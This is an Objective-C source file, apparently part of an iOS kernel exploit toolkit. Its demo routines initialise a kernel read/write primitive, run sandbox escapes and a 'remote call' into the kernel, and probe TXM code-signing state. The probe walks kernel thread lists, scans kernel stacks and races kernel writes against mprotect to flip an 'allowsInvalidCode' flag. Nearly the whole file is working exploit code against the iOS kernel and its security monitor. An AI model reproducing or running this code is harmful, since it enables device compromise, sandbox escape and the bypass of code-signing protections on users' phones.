#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern int ptrace(int request, pid_t pid, void* addr, int data);
extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gEVA = 0;
static volatile uint64_t gECycles = 0;
static volatile uint64_t gETid64 = 0;
static volatile int gEMpFail = 0;

static void* P1gWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    uint64_t tid = 0;
    pthread_threadid_np(pthread_self(), &tid);
    gETid64 = tid;
    void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    TXMP1_LOG(@"worker mmap p=%p tid=%llu port=%#llx errno=%d", p, (unsigned long long)tid, gEPort, errno);
    if (p == MAP_FAILED) { gEStage = -1; return NULL; }
    gEVA = (uint64_t)p;
    gEStage = 1;
    uint64_t cyc = 0;
    while (!gEStop) {
        if (gEStage == 10 || gEStage == 1) {
            if (mprotect(p, 0x4000, PROT_READ | PROT_EXEC) != 0) gEMpFail++;
            if (mprotect(p, 0x4000, PROT_READ | PROT_WRITE) != 0) gEMpFail++;
            cyc++;
            if ((cyc & 0x3f) == 0) gECycles = cyc;
        } else {
            usleep(1000);
        }
    }
    gECycles = cyc;
    munmap(p, 0x4000);
    return NULL;
}

static uint64_t P1gScanStack(uint64_t ksBase, uint64_t txmAS, uint64_t va) {
    uint8_t* buf = (uint8_t*)malloc(0x4000);
    memset(buf, 0, 0x4000);
    BOOL ok = krw_kreadbuf(ksBase, buf, 0x4000) == KRWStatusOK;
    if (!ok) { free(buf); TXMP1_LOG(@"stack kreadbuf failed at %#llx", (unsigned long long)ksBase); return 0; }
    uint64_t best = 0;
    int strongHits = 0;
    int sel2aCount = 0;
    for (uint32_t o = 0; o + 0x10 <= 0x4000; o += 4) {
        if (*(uint32_t*)(buf + o) == 0x2a) sel2aCount++;
    }
    for (uint32_t o = 0; o + 0x30 <= 0x4000; o += 8) {
        uint64_t a1 = *(uint64_t*)(buf + o + 8);
        uint64_t a2 = *(uint64_t*)(buf + o + 16);
        uint64_t a0 = *(uint64_t*)(buf + o);
        if (a1 == va && a2 == 0x4000) {
            uint32_t sel = *(uint32_t*)(buf + o + 0x20);
            uint32_t na = *(uint32_t*)(buf + o + 0x2c);
            TXMP1_LOG(@"strong stack cand: caller_sp=%#llx p=%#llx off=%#x a0=%#llx (txmAS=%#llx) sel=%u na=%u",
                      (unsigned long long)(ksBase + o), (unsigned long long)(ksBase + o + 0x20), o,
                      (unsigned long long)a0, (unsigned long long)txmAS, sel, na);
            if (a0 == txmAS && (sel == 0x2a || sel == 0x29 || sel == 0x28)) {
                strongHits++;
                if (!best) best = ksBase + o + 0x20;
            }
        }
    }
    if (!best) {
        int shown = 0;
        for (uint32_t o = 0x20; o + 0x10 <= 0x4000; o += 8) {
            uint32_t s = *(uint32_t*)(buf + o);
            uint32_t na = *(uint32_t*)(buf + o + 0xc);
            if (s == 0x2a && na == 3) {
                uint64_t arg0 = *(uint64_t*)(buf + o - 0x20);
                uint64_t arg1 = *(uint64_t*)(buf + o - 0x18);
                if (shown++ < 6) {
                    TXMP1_LOG(@"generic 0x2a cand p=%#llx off=%#x arg0(-0x20)=%#llx arg1(-0x18)=%#llx va=%#llx",
                              (unsigned long long)(ksBase + o), o, (unsigned long long)arg0, (unsigned long long)arg1, (unsigned long long)va);
                }
                if (!best && (arg1 == va || arg0 == txmAS)) best = ksBase + o;
            }
        }
    }
    TXMP1_LOG(@"stack scan base=%#llx sel2aWords=%d strongHits=%d best=%#llx",
              (unsigned long long)ksBase, sel2aCount, strongHits, (unsigned long long)best);
    free(buf);
    return best;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1g (safe verified stack only; pre-KRW ptrace PT_TRACE_ME test; race hammer)");
      uint32_t csOpsPre = 0;
      csops(getpid(), 0, &csOpsPre, 4);
      errno = 0;
      int pr = ptrace(0, getpid(), NULL, 0); // PT_TRACE_ME native XNU path -> cs_allow_invalid
      int prErr = errno;
      uint32_t csOpsPost = 0;
      csops(getpid(), 0, &csOpsPost, 4);
      TXMP1_LOG(@"pre-KRW ptrace(PT_TRACE_ME,self): ret=%d errno=%d csops before=%#x after=%#x", pr, prErr, csOpsPre, csOpsPost);

      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly (no panic): %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", slide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          TXMP1_LOG(@"layout resolve failed");
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint32_t csOpsFlags0 = 0;
      csops(getpid(), 0, &csOpsFlags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"selfTask=%#llx firstThread=%#llx ctid0=%u map=%#llx pmap=%#llx txmAS=%#llx type24=%u allow0=%u csflags=%#x csops=%#x",
                (unsigned long long)selfTask, (unsigned long long)firstThread, firstCtid,
                (unsigned long long)map, (unsigned long long)pmap, (unsigned long long)txmAS,
                asType24, allow0, csflags0, csOpsFlags0);

      gEStage = 0; gEStop = 0; gEPort = 0; gEVA = 0; gECycles = 0; gETid64 = 0; gEMpFail = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1gWorker, NULL);
      for (int i = 0; i < 2000 && gEStage != 1; i++) usleep(1000);
      __sync_synchronize();
      gEStage = 10;
      for (int i = 0; i < 2000 && gECycles < 200; i++) usleep(1000);
      TXMP1_LOG(@"worker pre-scan cycles=%llu mprotectFail=%d", (unsigned long long)gECycles, gEMpFail);

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      TXMP1_LOG(@"port kobject resolve ok=%d wThreadPort=%#llx (worker tid64=%#llx)", rok, (unsigned long long)wThreadPort, (unsigned long long)gETid64);

      uint64_t wThread = 0;
      uint64_t cur = firstThread;
      uint64_t seen[64] = {0};
      int nSeen = 0;
      uint32_t ttt = lay->thread_task_threads;
      for (int idx = 0; idx < 64 && cur; idx++) {
          if (cur < gKmapMin || cur >= gKmapMax || (cur & 7)) { TXMP1_LOG(@"walk stop bad cur=%#llx", (unsigned long long)cur); break; }
          BOOL already = NO;
          for (int s = 0; s < nSeen; s++) if (seen[s] == cur) already = YES;
          if (already) break;
          seen[nSeen++] = cur;

          uint32_t ctid32 = 0;
          TXMP1Read(cur + lay->thread_ctid, &ctid32, 4);
          uint64_t kstackRaw = TXMP1Read64(cur + 0xf0);
          uint64_t ssRaw = TXMP1Read64(cur + 0x150);
          uint64_t troOffVal = TXMP1Read64(cur + lay->thread_t_tro);
          TXMP1_LOG(@"thr[%d] t=%#llx ctid=%u tid64=%#llx f0=%#llx f0canon=%#llx 150=%#llx troField=%#llx troOff=%#x",
                    idx, (unsigned long long)cur, ctid32, (unsigned long long)TXMP1Read64(cur + lay->thread_ctid),
                    (unsigned long long)kstackRaw, (unsigned long long)RCDemoPointerForAccess(kstackRaw),
                    (unsigned long long)ssRaw, (unsigned long long)troOffVal, lay->thread_t_tro);

          if ((gETid64 && (uint32_t)TXMP1Read64(cur + lay->thread_ctid) == (uint32_t)gETid64) ||
              (gETid64 && ctid32 == (uint32_t)gETid64) || (wThreadPort && cur == wThreadPort)) {
              wThread = cur;
          }

          uint64_t rawNext = TXMP1Read64(cur + ttt);
          uint64_t c1 = RCDemoPointerForAccess(rawNext);
          uint64_t nextBase = 0;
          if (c1 >= gKmapMin && c1 < gKmapMax) {
              // c1 is list-linked thread link field inside a live thread struct -> reading it is mapped-safe.
              uint64_t tro1 = RCDemoPointerForAccess(TXMP1Read64(c1 + lay->thread_t_tro - ttt + ttt));
              (void)tro1;
              // For LIST_ENTRY next pointing to &next->task_threads (or queue pointing to next base):
              // test both candidate bases by checking ctid nonzero and alignment plausibility only after reading link.
          }
          // Standard XNU task_threads is queue_chain_t/list_entry: check prev link consistency.
          if (c1 >= gKmapMin && c1 < gKmapMax) {
              uint64_t prevOfNext = TXMP1Read64(c1 + 8); // le_prev if c1 points to link field
              uint64_t prevCan = RCDemoPointerForAccess(prevOfNext);
              if (prevCan == (cur + ttt)) {
                  nextBase = c1 - ttt; // c1 = &next_thread->task_threads
              } else {
                  uint64_t prevAtThreadPlus8 = TXMP1Read64(c1 + ttt + 8);
                  uint64_t prevCan2 = RCDemoPointerForAccess(prevAtThreadPlus8);
                  if (prevCan2 == (cur + ttt)) nextBase = c1; // c1 = next_thread base (link offset ttt inside)
              }
          }
          if (nextBase && nextBase >= gKmapMin && nextBase < gKmapMax) {
              // self-check thread_ro owner when tro pointer canonicalizes into kernel space
              uint64_t troP = RCDemoPointerForAccess(TXMP1Read64(nextBase + lay->thread_t_tro));
              if (!(troP >= gKmapMin && troP < gKmapMax)) { nextBase = 0; }
          }
          if (!nextBase || nextBase == firstThread) break;
          cur = nextBase;
      }
      TXMP1_LOG(@"worker thread match=%#llx portKobj=%#llx nWalked=%d", (unsigned long long)wThread, (unsigned long long)wThreadPort, nSeen);

      // Also verify wThreadPort directly as thread_t candidate by comparing its fields against list-walked thread.
      uint64_t targetT = wThread ? wThread : 0;
      uint64_t pAddr = 0;
      uint64_t va = gEVA;
      uint64_t tChoices[2] = {targetT, wThreadPort};
      for (int ti = 0; ti < 2; ti++) {
          uint64_t tObj = tChoices[ti];
          if (!tObj || tObj < gKmapMin || tObj >= gKmapMax) continue;
          // Only read within first 0x600 bytes (thread struct size > 0x600, same mapped zone page).
          uint64_t ksRaw = TXMP1Read64(tObj + 0xf0);
          uint64_t ssRaw = TXMP1Read64(tObj + 0x150);
          uint64_t ksBase = ksRaw & 0xffffffffffffc000ULL; // raw is plain str x1, not PAC'd
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          BOOL alignOK = (ksRaw & 0x3fffULL) == 0;
          BOOL containOK = (ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000ULL);
          TXMP1_LOG(@"tObj[%d]=%#llx ksRaw(+f0)=%#llx alignOK=%d ssCanon=%#llx containOK=%d",
                    ti, (unsigned long long)tObj, (unsigned long long)ksRaw, alignOK, (unsigned long long)ssCanon, containOK);
          if (!alignOK || !containOK || ksRaw < gKmapMin || ksRaw + 0x4000 > gKmapMax) {
              // log nonzero qwords in first 0x600 bytes (within thread struct, no deref of targets)
              NSString* line1 = @"";
              int cnt = 0;
              for (uint32_t off = 0; off < 0x600; off += 8) {
                  uint64_t v = TXMP1Read64(tObj + off);
                  if (v != 0 && (off >= 0xd0 && off <= 0x200)) {
                      line1 = [line1 stringByAppendingFormat:@"%x:%#llx ", off, v];
                      cnt++;
                  }
              }
              TXMP1_LOG(@"tObj[%d] qwords 0xd0..0x200 (cnt=%d): %@", ti, cnt, line1);
              continue;
          }
          pAddr = P1gScanStack(ksBase, txmAS, va);
          if (pAddr) break;
      }
      TXMP1_LOG(@"selected pAddr=%#llx", (unsigned long long)pAddr);

      BOOL hit = NO;
      uint64_t wOK = 0, wTry = 0;
      uint8_t allowAfter = allow0;
      if (pAddr) {
          uint64_t origP0 = TXMP1Read64(pAddr);
          uint32_t naNow = 0, selNow = 0;
          TXMP1Read(pAddr, &selNow, 4);
          TXMP1Read(pAddr + 0xc, &naNow, 4);
          TXMP1_LOG(@"pre-race [p]=%#llx selNow=%u naNow=%u txmType24=%u allow0=%u", origP0, selNow, naNow, asType24, allow0);
          uint32_t lowSel = (uint32_t)(origP0 & 0xffffffffULL);
          BOOL safeSlot = (lowSel >= 0x28 && lowSel <= 0x2d) && (naNow >= 1 && naNow <= 7) && (asType24 != 1);
          if (safeSlot) {
              uint64_t modVal = (origP0 & 0xffffffff00000000ULL) | 0x29ULL;
              struct timespec tsStart, tsNow, tsLog;
              clock_gettime(CLOCK_MONOTONIC, &tsStart);
              tsLog = tsStart;
              while (1) {
                  for (int i = 0; i < 128; i++) {
                      wTry++;
                      if (krw_kwrite64_exact_noreadback(pAddr, modVal) == KRWStatusOK) wOK++;
                  }
                  uint8_t ab = 0;
                  if (krw_kreadbuf(txmAS + 0x30, &ab, 1) == KRWStatusOK) {
                      if (ab & 1) {
                          hit = YES;
                          allowAfter = ab;
                          TXMP1_LOG(@"RACE HIT DETECTED! allowsInvalidCode byte=%u after wOK=%llu (wTry=%llu) mprotectCycles=%llu",
                                    ab, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)gECycles);
                          break;
                      }
                  }
                  clock_gettime(CLOCK_MONOTONIC, &tsNow);
                  double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
                  double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
                  if (sinceLog >= 1.0) {
                      uint64_t liveP = TXMP1Read64(pAddr);
                      tsLog = tsNow;
                      TXMP1_LOG(@"race t=%.2fs wOK=%llu wTry=%llu liveP=%#llx allowByte=%u cyc=%llu mpFail=%d",
                                elapsed, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)liveP,
                                ab, (unsigned long long)gECycles, gEMpFail);
                  }
                  if (elapsed >= 10.0) {
                      TXMP1_LOG(@"race window ended (10s) wOK=%llu wTry=%llu allowByte=%u", (unsigned long long)wOK, (unsigned long long)wTry, ab);
                      break;
                  }
              }
          } else {
              TXMP1_LOG(@"race skipped: slot failed safety checks");
          }
      }

      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      uint32_t csAfter = 0, csOpsAfter = 0;
      TXMP1Read(procRO + 0x24, &csAfter, 4);
      csops(getpid(), 0, &csOpsAfter, 4);
      TXMP1_LOG(@"POST race: mprotect cycles=%llu wOK=%llu allowByte after=%u (was %u) csflags=%#x csops=%#x hit=%d",
                (unsigned long long)gECycles, (unsigned long long)wOK, allowAfter, allow0, csAfter, csOpsAfter, hit);

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
